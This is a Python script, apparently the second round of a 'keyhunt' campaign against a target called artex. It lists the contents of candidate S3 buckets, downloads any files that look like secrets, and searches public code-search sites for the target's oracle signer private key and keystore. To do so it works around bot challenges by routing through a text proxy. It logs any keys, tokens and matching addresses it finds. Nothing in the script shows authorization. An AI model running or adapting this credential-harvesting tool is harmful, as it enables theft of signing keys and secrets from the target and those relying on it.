#!/usr/bin/env python3
"""Intent 140226 round 2 — fixed S3 ListObjectsV2 on all 15 candidate buckets,
grep.app retry (challenge-aware), searchcode alternative endpoints.
Reuses helpers from arch_sweep_140226.py (same scripts/ directory)."""
import base64
import hashlib
import json
import os
import re
import time
import urllib.parse
from datetime import datetime, timezone

import requests

import arch_sweep_140226 as base

OUT_DIR = "results-140226b"
RAW_DIR = os.path.join(OUT_DIR, "raw")
os.makedirs(RAW_DIR, exist_ok=True)
base.OUT_DIR = OUT_DIR
base.RAW_DIR = RAW_DIR
base.RECORDS = []
base.REQUEST_COUNT = 0
base.HITS["keys"] = []
base.HITS["oracle_vars"] = []
base.HITS["tokens"] = []
base.HITS["oprefs"] = []
base.HITS["keystore_blocks"] = []
base.HITS["aws"] = []
base.HITS["addresses"] = []
base.SEEN_KEYS = set()

BUCKETS = base.BUCKETS


def s3_list(bucket, host_style):
    nm = f"s3_{'vh' if host_style else 'path'}_{bucket}"
    url = f"https://{bucket}.s3.amazonaws.com/" if host_style else "https://s3.amazonaws.com/" + bucket
    rec = base.fetch(nm, url, params={"list-type": "2", "max-keys": "1000"}, retries=2, timeout=30, save_raw=True)
    if rec["status"] in (301, 307, 308, 400) and rec.get("region"):
        region = rec["region"]
        rec = base.fetch(nm + "_" + region,
                         (f"https://{bucket}.s3.{region}.amazonaws.com/" if host_style
                          else f"https://s3.{region}.amazonaws.com/{bucket}"),
                         params={"list-type": "2", "max-keys": "1000"}, retries=1, timeout=30, save_raw=True)
    body = rec.get("_body") or b""
    txt = body.decode("utf-8", "replace")
    keys = re.findall(r"<Key>(.*?)</Key>", txt)
    code = re.findall(r"<Code>(.*?)</Code>", txt)
    msg = re.findall(r"<Message>(.*?)</Message>", txt)
    name = re.findall(r"<Name>(.*?)</Name>", txt)
    truncated = re.findall(r"<IsTruncated>(.*?)</IsTruncated>", txt)
    owner = re.findall(r"<DisplayName>(.*?)</DisplayName>", txt)
    rec["parsed"] = {
        "error_code": code[0] if code else None,
        "error_msg": msg[0] if msg else None,
        "name": name[0] if name else None,
        "owner": owner[0] if owner else None,
        "keys_n": len(keys),
        "is_truncated": truncated[0] if truncated else None,
        "sample_keys": keys[:30],
        "interesting_keys": [k for k in keys if re.search(r"artex|oracle|signer|secret|\.env|key|tfstate|state|config", k, re.I)][:80],
    }
    print(f"  S3 {bucket} status={rec['status']} keys={len(keys)} code={code[:1]} region={rec.get('region')}", flush=True)
    if keys and rec["status"] == 200:
        nfetch = 0
        for k in rec["parsed"]["interesting_keys"]:
            if nfetch >= 6:
                break
            if not re.search(r"\.(json|env|yml|yaml|txt|tfstate|properties|ini|conf)$|^[^/]+$", k, re.I):
                continue
            objurl = f"https://{bucket}.s3.amazonaws.com/" + urllib.parse.quote(k, safe="/")
            base.fetch("s3obj_" + bucket + "_" + re.sub(r"[^A-Za-z0-9._-]", "_", k)[:80], objurl,
                       retries=1, timeout=25)
            nfetch += 1
    return rec


def part_s3():
    for b in BUCKETS:
        try:
            rec = s3_list(b, True)
            if rec["status"] not in (200,) and not (rec.get("parsed") or {}).get("keys_n"):
                s3_list(b, False)
        except Exception as e:
            base.RECORDS.append({"name": "s3_exc_" + b, "status": None, "error": repr(e)[:200]})


def part_grepapp():
    queries = ["ORACLE_SIGNER_PRIVATE_KEY", "ORACLE_SIGNER_KEYSTORE_JSON",
               "oracle-signer-production", "artex/oracle-signer"]
    # prime cookies from the homepage
    try:
        base.REQUEST_COUNT += 1
        r = base.SESSION.get("https://grep.app/", timeout=30)
        print("grep.app home", r.status_code, len(r.content), dict(r.headers).get("set-cookie", "")[:120], flush=True)
    except Exception as e:
        print("grep.app home err", repr(e)[:120])
    for qq in queries:
        rec = base.fetch("grepapp2_" + re.sub(r"[^A-Za-z0-9]", "_", qq), "https://grep.app/api/search",
                         params={"q": qq}, headers={"Accept": "application/json", "Referer": "https://grep.app/",
                                                    "Origin": "https://grep.app"},
                         retries=2, timeout=40, backoff=(5, 15))
        j = base.jbody(rec)
        if isinstance(j, dict):
            rec["parsed"] = {"keys": list(j.keys())[:8], "total": (j.get("hits") or {}).get("total") if isinstance(j.get("hits"), dict) else None,
                             "error": j.get("error")}
        else:
            rec["parsed"] = {"raw_head": (rec.get("_body") or b"")[:200].decode("utf-8", "replace")}
        time.sleep(1.5)
        # HTML search page fallback (may embed hits server-side)
        hrec = base.fetch("grepapp_html_" + re.sub(r"[^A-Za-z0-9]", "_", qq), "https://grep.app/search",
                          params={"q": qq}, headers={"Accept": "text/html"},
                          retries=1, timeout=40)
        htxt = (hrec.get("_body") or b"").decode("utf-8", "replace")
        hrec["parsed"] = {"has_private_key_str": "ORACLE_SIGNER" in htxt,
                          "title": (re.search(r"<title[^>]*>(.*?)</title>", htxt, re.S) or [None, None])[1],
                          "len": len(htxt)}
        # r.jina.ai text proxy
        jrec = base.fetch("grepapp_jina_" + re.sub(r"[^A-Za-z0-9]", "_", qq),
                          "https://r.jina.ai/https://grep.app/search?q=" + urllib.parse.quote(qq),
                          headers={"Accept": "text/plain"}, retries=1, timeout=45)
        jtxt = (jrec.get("_body") or b"").decode("utf-8", "replace")
        jrec["parsed"] = {"has_ORACLE_SIGNER": "ORACLE_SIGNER" in jtxt, "len": len(jtxt),
                          "head": jtxt[:160].replace("\n", " ")}


def part_searchcode():
    queries = ["ORACLE_SIGNER_PRIVATE_KEY", "ORACLE_SIGNER_KEYSTORE_JSON",
               "oracle-signer-production", "artex/oracle-signer"]
    candidates = [
        ("codesearch_I", "https://searchcode.com/api/codesearch_I/", {"q": "ORACLE_SIGNER_PRIVATE_KEY"}),
        ("codesearch", "https://searchcode.com/api/codesearch/", {"q": "ORACLE_SIGNER_PRIVATE_KEY"}),
        ("v1_codesearch", "https://searchcode.com/api/v1/codesearch/", {"q": "ORACLE_SIGNER_PRIVATE_KEY"}),
        ("search_api", "https://searchcode.com/api/search/", {"q": "ORACLE_SIGNER_PRIVATE_KEY"}),
        ("html_search", "https://searchcode.com/", {"q": "ORACLE_SIGNER_PRIVATE_KEY"}),
    ]
    working = None
    for nm, url, params in candidates:
        rec = base.fetch("sc_probe_" + nm, url, params=params,
                         headers={"Accept": "application/json, text/html"}, retries=1, timeout=30)
        j = base.jbody(rec)
        if rec["status"] == 200 and isinstance(j, dict):
            working = (nm, url)
            rec["parsed"] = {"keys": list(j.keys())[:10], "total": j.get("total")}
            break
        rec["parsed"] = {"raw_head": (rec.get("_body") or b"")[:150].decode("utf-8", "replace")}
    if working:
        for qq in queries:
            rec = base.fetch("searchcode2_" + re.sub(r"[^A-Za-z0-9]", "_", qq), working[1],
                             params={"q": qq}, headers={"Accept": "application/json"}, retries=1, timeout=30)
            j = base.jbody(rec)
            rec["parsed"] = {"total": j.get("total") if isinstance(j, dict) else None,
                             "results_n": len(j.get("results") or []) if isinstance(j, dict) and isinstance(j.get("results"), list) else None}


def main():
    started = datetime.now(timezone.utc).isoformat()
    for nm, fn in [("c_s3", part_s3), ("b_grepapp", part_grepapp), ("b_searchcode", part_searchcode)]:
        try:
            print("=== section", nm, flush=True)
            fn()
        except Exception as e:
            import traceback
            print("SECTION ERROR", nm, repr(e), flush=True)
            base.RECORDS.append({"name": "SECTION_ERROR_" + nm, "error": traceback.format_exc()[-500:], "status": None})

    for r in base.RECORDS:
        r.pop("_body", None)
    out = {
        "intent": 140226, "round": "b", "started": started,
        "finished": datetime.now(timezone.utc).isoformat(), "requests": base.REQUEST_COUNT,
        "records": base.RECORDS,
        "hits": {k: (v if not isinstance(v, set) else len(v)) for k, v in base.HITS.items()},
    }
    with open(os.path.join(OUT_DIR, "keyhunt-results-140226b.json"), "w") as f:
        json.dump(out, f, indent=1)

    lines = [f"INTENT 140226 ROUND B started={started} finished={out['finished']} requests={base.REQUEST_COUNT}",
             f"keys_in_context={len(base.HITS['keys'])} oracle_vars={len(base.HITS['oracle_vars'])} tokens={len(base.HITS['tokens'])} "
             f"keystore={len(base.HITS['keystore_blocks'])} addr_hits={len(base.HITS['addresses'])}", ""]
    lines.append("== KEY-FOUND ==")
    for k in base.HITS["keys"]:
        lines.append(f"KEY-FOUND | {k['key']} | SOURCE={k['source']} | DERIVED={k['derived']} | addr_match={k['addr_match']} | ctx={k['context'][:160]}")
    lines.append("== ORACLE_SIGNER_* ==")
    for o in base.HITS["oracle_vars"][:200]:
        lines.append(f"ORACLE | {o.get('assign') or o.get('snippet')} | SOURCE={o['source']}")
    lines.append("== TOKENS ==")
    for t in base.HITS["tokens"][:200]:
        lines.append(f"TOKEN({t['class']}) | {t['token']} | SOURCE={t['source']}")
    lines.append("== KNOWN ADDR HITS ==")
    for a in base.HITS["addresses"][:200]:
        lines.append(f"ADDR | {a['addr']} | SOURCE={a['source']} | ctx={a['context']}")
    lines.append("")
    lines.append("== PER-REQUEST ==")
    for r in base.RECORDS:
        pj = r.get("parsed")
        extra = json.dumps(pj, ensure_ascii=False)[:700] if isinstance(pj, (dict, list)) else ""
        lines.append(f"{r.get('status')} | {r['name']} | {r.get('bytes', 0)}b | {str(r.get('url'))[:160]} | err={r.get('error')} | parsed={extra}")
    lines.append("")
    lines.append("== S3 SUMMARY ==")
    for r in base.RECORDS:
        if r["name"].startswith("s3_") and "s3obj_" not in r["name"] and "s3_exc" not in r["name"]:
            p = r.get("parsed") or {}
            lines.append(f"S3BUCKET | {r['name']} | status={r.get('status')} | name={p.get('name')} | owner={p.get('owner')} | code={p.get('error_code')} | keys={p.get('keys_n')} | trunc={p.get('is_truncated')} | sample={p.get('sample_keys', [])[:6]} | inter={p.get('interesting_keys', [])[:12]}")
    with open(os.path.join(OUT_DIR, "summary-140226b.txt"), "w") as f:
        f.write("\n".join(lines) + "\n")
    print("DONE", out["finished"], "requests", base.REQUEST_COUNT, flush=True)


if __name__ == "__main__":
    main()
